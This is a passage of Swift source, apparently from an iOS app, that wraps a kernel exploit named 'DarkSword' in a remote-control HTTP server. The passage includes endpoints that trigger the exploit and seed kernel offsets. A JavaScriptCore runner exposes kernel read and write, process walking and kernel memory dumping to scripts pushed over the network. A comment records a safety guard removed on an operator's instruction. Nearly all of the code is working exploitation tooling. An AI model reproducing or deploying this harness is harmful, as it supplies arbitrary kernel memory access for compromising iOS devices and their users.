            "op_count": ds_get_op_count(),
            "op_budget_guard": Self.kOpBudgetGuard,
            "one_tap_running": CameraResultsStore.shared.oneTapRunning,
            "one_tap_runs": CameraResultsStore.shared.oneTapRuns,
            "saved_kernprocoff": savedOff,
            "has_kernelcache_file": hasKcache,
            "uptime_s": Int(Date().timeIntervalSince(startWallTime)),
            "system_uptime_s": Int(ProcessInfo.processInfo.systemUptime),
            "ip": Self.wifiIPv4(),
            "port": Self.port,
        ])
    }

    private func triggerOneTap() -> (Int, Data, String?) {
        // R30: op-count guard REMOVED by operator instruction (2026-10-11).
        // Mitigation is the automatic nuke-style teardown at every one-tap
        // completion (restores ICMPv6 filters / closes handles), which is
        // the same cleanup the panic-postmortem recommended. op_count is
        // still reported everywhere for monitoring.
        let ops = ds_get_op_count()
        guard !CameraResultsStore.shared.oneTapRunning else {
            return err(409, ["error": "one-tap already running"])
        }
        DispatchQueue.main.async {
            globallogger.log("[remote] one-tap triggered remotely (op_count=\(ops))")
            CameraToolsView.geckoOneTapFrameCapture()
        }
        return ok(["accepted": true, "action": "onetap", "op_count_at_start": ops])
    }

    private func seedKernprocoff(_ body: Data) -> (Int, Data, String?) {
        guard let obj = try? JSONSerialization.jsonObject(with: body) as? [String: Any] else {
            return err(400, ["error": "bad json body"])
        }
        if let clear = obj["clear"] as? Bool, clear {
            UserDefaults.standard.removeObject(forKey: "gecko.kernprocoff")
            globallogger.log("[remote] kernprocoff key cleared")
            return ok(["cleared": true])
        }
        guard let valueStr = obj["value"] as? String else {
            return err(400, ["error": "expected json {\"value\":\"0x...\"} or {\"clear\":true}"])
        }
        var s = valueStr.trimmingCharacters(in: .whitespaces)
        if s.hasPrefix("0x") || s.hasPrefix("0X") { s.removeFirst(2) }
        guard let v = UInt64(s, radix: 16) else {
            return err(400, ["error": "not a hex number: \(s)"])
        }
        UserDefaults.standard.set(NSNumber(value: v), forKey: "gecko.kernprocoff")
        globallogger.log("[remote] kernprocoff seeded: 0x\(String(v, radix: 16))")
        return ok(["seeded": String(format: "0x%llx", v)])
    }

    // MARK: helpers

    // R30: seed/clear the allproc head offset (the runtime-search entry for
    // the process walk). Accepts either a static kernel address (0xfffffff0...)
    // or a plain offset from the __TEXT base; stored as the offset so it
    // survives boots with different slides.
    private func seedProchead(_ body: Data) -> (Int, Data, String?) {
        guard let obj = try? JSONSerialization.jsonObject(with: body) as? [String: Any] else {
            return err(400, ["error": "bad json body"])
        }
        if let clear = obj["clear"] as? Bool, clear {
            UserDefaults.standard.removeObject(forKey: "gecko.allprocoff")
            globallogger.log("[remote] allprocoff cleared — proclist falls back to kernproc-global entry")
            return ok(["cleared": true])
        }
        guard let valueStr = obj["value"] as? String else {
            return err(400, ["error": "expected json {\"value\":\"0x...\"} or {\"clear\":true}"])
        }
        var s = valueStr.trimmingCharacters(in: .whitespaces)
        if s.hasPrefix("0x") || s.hasPrefix("0X") { s.removeFirst(2) }
        guard let v = UInt64(s, radix: 16) else {
            return err(400, ["error": "not a hex number: \(s)"])
        }
        let staticTextBase: UInt64 = 0xfffffff007004000
        let off = v >= staticTextBase ? v - staticTextBase : v
        guard off > 0 && off <= 0x10000000 else {
            return err(400, ["error": "offset out of sane range"])
        }
        UserDefaults.standard.set(NSNumber(value: off), forKey: "gecko.allprocoff")
        globallogger.log("[remote] allprocoff seeded: offset 0x\(String(off, radix: 16)) — proclist entry = allproc-head-override")
        return ok(["seeded_offset": String(format: "0x%llx", off)])
    }

    // One broadcast datagram to the discard port (9). The payload is
    // irrelevant — the point is to make the app INITIATE local-network
    // traffic so iOS shows the permission prompt and unblocks inbound.
    static func triggerLocalNetworkPrompt() {
        let sock = socket(AF_INET, SOCK_DGRAM, 0)
        guard sock >= 0 else {
            globallogger.log("[remote] trigger socket failed")
            return
        }
        defer { close(sock) }
        var yes: Int32 = 1
        setsockopt(sock, SOL_SOCKET, SO_BROADCAST, &yes, socklen_t(MemoryLayout<Int32>.size))
        var addr = sockaddr_in()
        addr.sin_family = sa_family_t(AF_INET)
        addr.sin_port = UInt16(9).bigEndian
        addr.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        inet_pton(AF_INET, "255.255.255.255", &addr.sin_addr)
        let payload: [UInt8] = Array("gecko-localnet-trigger".utf8)
        let sent = payload.withUnsafeBufferPointer { buf in
            withUnsafePointer(to: &addr) { ap in
                ap.withMemoryRebound(to: sockaddr.self, capacity: 1) { sa in
                    sendto(sock, buf.baseAddress, buf.count, 0, sa, socklen_t(MemoryLayout<sockaddr_in>.size))
                }
            }
        }
        globallogger.log("[remote] local-network trigger sent (\(sent) bytes) — if iOS shows a Local Network prompt, tap Allow")
    }

    static func wifiIPv4() -> String {
        var ifaddr: UnsafeMutablePointer<ifaddrs>?
        guard getifaddrs(&ifaddr) == 0, let first = ifaddr else { return "unknown" }
        defer { freeifaddrs(ifaddr) }
        var ptr: UnsafeMutablePointer<ifaddrs>? = first
        while let p = ptr {
            let ifa = p.pointee
            let name = String(cString: ifa.ifa_name)
            if (name == "en0" || name == "en1"),
               let sa = ifa.ifa_addr, sa.pointee.sa_family == UInt8(AF_INET) {
                var host = [CChar](repeating: 0, count: Int(NI_MAXHOST))
                if getnameinfo(sa, socklen_t(sa.pointee.sa_len), &host, socklen_t(host.count), nil, 0, NI_NUMERICHOST) == 0 {
                    let s = String(cString: host)
                    if !s.hasPrefix("169.254") { return s }
                }
            }
            ptr = ifa.ifa_next
        }
        return "unknown"
    }
}

// MARK: - Dynamic module runner (R31)
//
// JavaScriptCore-powered dynamic exploration: the workstation pushes JS
// source over POST /module/run; it executes against the live kernel
// primitive with arm/teardown orchestration, and the console comes back
// via GET /module/status. Zero rebuilds between iterations.
//
// Loop: arm -> run module -> teardown -> console -> (workstation devises
// next module) -> repeat.
//
// Bridge contract: ALL 64-bit kernel values cross the JS boundary as hex
// STRINGS (JS numbers lose precision above 2^53; kernel pointers are
// ~2^64). Modules use BigInt arithmetic and the prelude helpers.

final class ModuleRunner {
    static let shared = ModuleRunner()

    private let stateLock = NSLock()
    private var runningId = 0
    private var nextId = 1
    private var results: [[String: Any]] = []      // last 8 finished runs

    // MARK: submission

    func submit(src: String, arm: Bool, teardown: Bool) -> (Int, [String: Any]) {
        stateLock.lock()
        if runningId != 0 {
            stateLock.unlock()
            return (409, ["error": "a module is already running", "running_id": runningId])
        }
        let id = nextId
        nextId += 1
        runningId = id
        stateLock.unlock()

        DispatchQueue.global(qos: .userInitiated).async { [self] in
            execute(id: id, src: src, arm: arm, teardown: teardown)
        }
        return (200, ["accepted": true, "id": id, "arm": arm, "teardown": teardown])
    }

    func statusJSON(id requested: String?) -> (Int, Data, String?) {
        stateLock.lock()
        let running = runningId
        var finished = results
        stateLock.unlock()
        var obj: [String: Any] = ["running": running != 0, "running_id": running]
        if let rs = requested, let rid = Int(rs) {
            obj["result"] = finished.first { ($0["id"] as? Int) == rid } ?? NSNull()
        } else {
            obj["results"] = finished
        }
        let data = (try? JSONSerialization.data(withJSONObject: obj)) ?? Data("{}".utf8)
        return (200, data, nil)
    }

    // MARK: execution

    private func execute(id: Int, src: String, arm: Bool, teardown: Bool) {
        let t0 = Date()
        var console: [String] = []
        let cLock = NSLock()
        var ok = true
        var failure: String? = nil

        func emit(_ line: String) {
            cLock.lock()
            if console.count < 6000 { console.append(line) }
            cLock.unlock()
            globallogger.log("[module\(id)] \(line)")
        }

        var armed = ds_is_ready()
        if arm && !armed {
            emit("arming DarkSword…")
            let sem = DispatchSemaphore(value: 0)
            DispatchQueue.main.async {
                GeckoManager.shared.run { success in
                    armed = success
                    sem.signal()
                }
            }
            if sem.wait(timeout: .now() + 90) == .timedOut {
                emit("!! arm timed out (90s)")
                ok = false
                failure = "arm timeout"
                armed = false
            } else if armed {
                emit(String(format: "primitive ready (base 0x%llx slide 0x%llx ops %llu)",
                            ds_get_kernel_base(), ds_get_kernel_slide(), ds_get_op_count()))
            } else {
                emit("!! DarkSword exploit FAILED")
                ok = false
                failure = "arm failed"
            }
        }

        if ok {
            let opsBefore = ds_get_op_count()
            let ctx = JSContext()!
            ctx.exceptionHandler = { _, ex in
                emit("!! JS exception: \(ex?.toString() ?? "?")")
            }

            func parseU64(_ s: String) -> UInt64 {
                var t = s.trimmingCharacters(in: .whitespaces)
                if t.hasPrefix("0x") || t.hasPrefix("0X") { t.removeFirst(2) }
                return UInt64(t, radix: 16) ?? UInt64(t) ?? 0
            }
            func hex(_ v: UInt64) -> String { String(format: "0x%llx", v) }

            let logBlock: @convention(block) (String) -> Void = { s in emit(s) }
            // R35: kernelcache symbol lookup via XPF/choma (loaded from the
            // saved kernelcache path on first use).
            let ksymBlock: @convention(block) (String) -> String = { nm in
                let v = nm.withCString { gecko_resolve_symbol($0) }
                return String(format: "0x%llx", v)
            }
            // R32: PAC/SMR-aware pointer reads — object pointer fields on this
            // build are signed (v3 module proof); these are the C primitives
            // the proven ioreg code itself uses (kread_ptr / kread_smrptr).
            let kreadptrBlock: @convention(block) (String) -> String = { a in
                guard ds_is_ready() else { return "0x0" }
                return String(format: "0x%llx", ds_kreadptr(parseU64(a)))
            }
            let ksmrptrBlock: @convention(block) (String) -> String = { a in
                guard ds_is_ready() else { return "0x0" }
                return String(format: "0x%llx", ds_kreadsmrptr(parseU64(a)))
            }
            let kread64Block: @convention(block) (String) -> String = { a in
                guard ds_is_ready() else { return "0x0" }
                return hex(ds_kread64(parseU64(a)))
            }
            let kread32Block: @convention(block) (String) -> Double = { a in
                guard ds_is_ready() else { return 0 }
                return Double(ds_kread32(parseU64(a)))
            }
            let kread16Block: @convention(block) (String) -> Double = { a in
                guard ds_is_ready() else { return 0 }
                return Double(ds_kread16(parseU64(a)))
            }
            let kread8Block: @convention(block) (String) -> Double = { a in
                guard ds_is_ready() else { return 0 }
                return Double(ds_kread8(parseU64(a)))
            }
            let kwrite64Block: @convention(block) (String, String) -> Bool = { a, v in
                guard ds_is_ready() else { return false }
                ds_kwrite64(parseU64(a), parseU64(v))
                return true
            }
            let kwrite32Block: @convention(block) (String, Double) -> Bool = { a, v in
                guard ds_is_ready() else { return false }
                ds_kwrite32(parseU64(a), UInt32(truncatingIfNeeded: UInt64(v)))
                return true
            }
            let readStrBlock: @convention(block) (String, Double) -> String = { a, maxLen in
                guard ds_is_ready() else { return "" }
                let n = min(Int(maxLen), 200)
                guard n > 0 else { return "" }
                var buf = [UInt8](repeating: 0, count: n)
                ds_kreadbuf(parseU64(a), &buf, UInt64(n))
                if let e = buf.firstIndex(of: 0) { buf.removeSubrange(e...) }
                return String(bytes: buf, encoding: .utf8)
                    ?? buf.map { String(format: "%02x", $0) }.joined()
            }
            let readHexBlock: @convention(block) (String, Double) -> String = { a, lenD in
                guard ds_is_ready() else { return "" }
                let n = min(Int(lenD), 4096)
                guard n > 0 else { return "" }
                var buf = [UInt8](repeating: 0, count: n)
                ds_kreadbuf(parseU64(a), &buf, UInt64(n))
                return buf.map { String(format: "%02x", $0) }.joined()
            }
            let hexdumpBlock: @convention(block) (String, Double) -> String = { a, lenD in
                guard ds_is_ready() else { return "" }
                var n = min(Int(lenD), 512)
                guard n > 0 else { return "" }
                var buf = [UInt8](repeating: 0, count: n)
                ds_kreadbuf(parseU64(a), &buf, UInt64(n))
                var out: [String] = []
                var off = 0
                while off < n {
                    let chunk = min(16, n - off)
                    let slice = buf[off..<(off + chunk)]
                    let hx = slice.map { String(format: "%02x", $0) }.joined(separator: " ")
                    let asc = slice.map { (32...126).contains($0) ? String(UnicodeScalar($0)) : "." }.joined()
                    out.append(String(format: "%08llx  %-47s  %@", UInt64(off), hx, asc))
                    off += chunk
                }
                return out.joined(separator: "\n")
            }
            let writeFileBlock: @convention(block) (String, String, Double) -> Double = { name, a, lenD in
                guard ds_is_ready() else { return 0 }
                let n = min(Int(lenD), 1_048_576)
                guard n > 0, !name.isEmpty, !name.contains("/") else { return 0 }
                var buf = [UInt8](repeating: 0, count: n)
                ds_kreadbuf(parseU64(a), &buf, UInt64(n))
                let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first
                guard let url = docs?.appendingPathComponent(name) else { return 0 }
                do { try Data(buf).write(to: url); return Double(n) } catch { return 0 }
            }
            let kbaseBlock: @convention(block) () -> String = { hex(ds_get_kernel_base()) }
            let kslideBlock: @convention(block) () -> String = { hex(ds_get_kernel_slide()) }
            let readyBlock: @convention(block) () -> Bool = { ds_is_ready() }
            let opsBlock: @convention(block) () -> Double = { Double(ds_get_op_count()) }
            let sleepBlock: @convention(block) (Double) -> Void = { ms in
                Thread.sleep(forTimeInterval: min(ms, 10_000) / 1000.0)
            }
            let proclistBlock: @convention(block) (String) -> String = { q in
                guard ds_is_ready() else { return "[]" }
                var count: Int32 = 0
                let list = proclist(q, &count)
                var out: [String] = []
                if let list {
                    for i in 0..<Int(count) {
                        let e = list[i]
                        let nm = withUnsafePointer(to: e.name) { p in
                            p.withMemoryRebound(to: CChar.self, capacity: 32) { String(cString: $0) }
                        }
                        let esc = nm.replacingOccurrences(of: "\\", with: "\\\\")
                                  .replacingOccurrences(of: "\"", with: "\\\"")
                        out.append(String(format: "{\"pid\":%d,\"uid\":%d,\"kaddr\":\"0x%llx\",\"name\":\"%@\"}",
                                          e.pid, e.uid, e.kaddr, esc))
                    }
                    free_proclist(list)
                }
                return "[" + out.joined(separator: ",") + "]"
            }

            ctx.setObject(logBlock, forKeyedSubscript: "log" as NSString)
            ctx.setObject(ksymBlock, forKeyedSubscript: "ksym" as NSString)
            ctx.setObject(kreadptrBlock, forKeyedSubscript: "kreadptr" as NSString)
            ctx.setObject(ksmrptrBlock, forKeyedSubscript: "ksmrptr" as NSString)
            ctx.setObject(kread64Block, forKeyedSubscript: "kread64" as NSString)
            ctx.setObject(kread32Block, forKeyedSubscript: "kread32" as NSString)
            ctx.setObject(kread16Block, forKeyedSubscript: "kread16" as NSString)
            ctx.setObject(kread8Block, forKeyedSubscript: "kread8" as NSString)
            ctx.setObject(kwrite64Block, forKeyedSubscript: "kwrite64" as NSString)
            ctx.setObject(kwrite32Block, forKeyedSubscript: "kwrite32" as NSString)
            ctx.setObject(readStrBlock, forKeyedSubscript: "readStr" as NSString)
            ctx.setObject(readHexBlock, forKeyedSubscript: "readHex" as NSString)
            ctx.setObject(hexdumpBlock, forKeyedSubscript: "hexdump" as NSString)
            ctx.setObject(writeFileBlock, forKeyedSubscript: "writeFile" as NSString)
            ctx.setObject(kbaseBlock, forKeyedSubscript: "kbase" as NSString)
            ctx.setObject(kslideBlock, forKeyedSubscript: "kslide" as NSString)
            ctx.setObject(readyBlock, forKeyedSubscript: "ready" as NSString)
            ctx.setObject(opsBlock, forKeyedSubscript: "ops" as NSString)
            ctx.setObject(sleepBlock, forKeyedSubscript: "sleepMs" as NSString)
            ctx.setObject(proclistBlock, forKeyedSubscript: "proclist" as NSString)

            // Prelude: console.log + BigInt-friendly helpers.
            ctx.evaluateScript(
                "var console = { log: function(){ log(Array.prototype.map.call(arguments, String).join(' ')); } };\n" +
                "function hex(x){ return '0x' + x.toString(16); }\n" +
                "function A(base, off){ return BigInt(base) + BigInt(off); }\n" +
                "function K(a){ return BigInt(kread64(a)); }\n"
            )

            let opsArmNote = String(format: "module start (ops %llu)", ds_get_op_count())
            emit(opsArmNote)
            _ = ctx.evaluateScript(src)
            emit(String(format: "module end (ops %llu, +%llu during run)",
                        ds_get_op_count(), ds_get_op_count() - opsBefore))
        }

        if teardown && armed {
            emit("teardown…")
            let sem2 = DispatchSemaphore(value: 0)
            DispatchQueue.main.async {
                GeckoManager.shared.teardownAppAction { tok, terr in
                    emit("teardown: \(tok ? "PASS" : "FAIL — \(terr ?? "unknown")")")
                    sem2.signal()
                }
            }
            _ = sem2.wait(timeout: .now() + 60)
        }

        cLock.lock()
        let consoleText = console.joined(separator: "\n")
        cLock.unlock()

        let result: [String: Any] = [
            "id": id,
            "ok": ok,
            "error": failure ?? NSNull(),
            "duration_s": Int(Date().timeIntervalSince(t0)),
            "ops_after": ds_get_op_count(),
            "console": consoleText,
        ]
        stateLock.lock()
        results.append(result)
        if results.count > 8 { results.removeFirst(results.count - 8) }
        runningId = 0
        stateLock.unlock()
    }
}
